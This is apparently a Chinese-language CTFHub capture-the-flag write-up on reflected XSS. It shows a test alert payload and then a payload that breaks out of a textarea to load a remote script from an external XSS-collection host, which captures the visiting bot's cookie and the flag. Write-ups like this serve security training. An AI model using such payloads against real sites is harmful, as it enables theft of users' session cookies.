---
title: 反射型XSS
date: 2021-12-05 10:28:01
tags: [Web,XSS,WriteUp,CTFHub]
categories: CTF
---
# 一、寻找漏洞

在搜索框中随意输入字符，发现输入的字符直接出现在界面上。
然后输入特殊字符进行尝试

```
<script>alert(1)</script>
//括号里的1可以为任意字符，将显示在弹窗界面上
```

出现了弹窗，表明网页没有对用户的输入进行处理，直接输出到界面上。
XSS漏洞出现。

# 二、实施攻击

在第一个搜索框中输入下面构造的payload，并点击submit

```
</textarea>'"><script src=http://xsscom.com//a0zR72></script>
//这个payload将执行http://xsscom.com//a0zR72下的项目代码
```

然后在网页源代码中查找到这个payload是完整的，同时submit点击之后，URL发生改变。

将改变后的URL在第二个搜索框中输入并send

此时XSS platform收到了报文，在cookies中发现了flag

`cookie : flag=ctfhub{3efc235465db70e45070d143}`

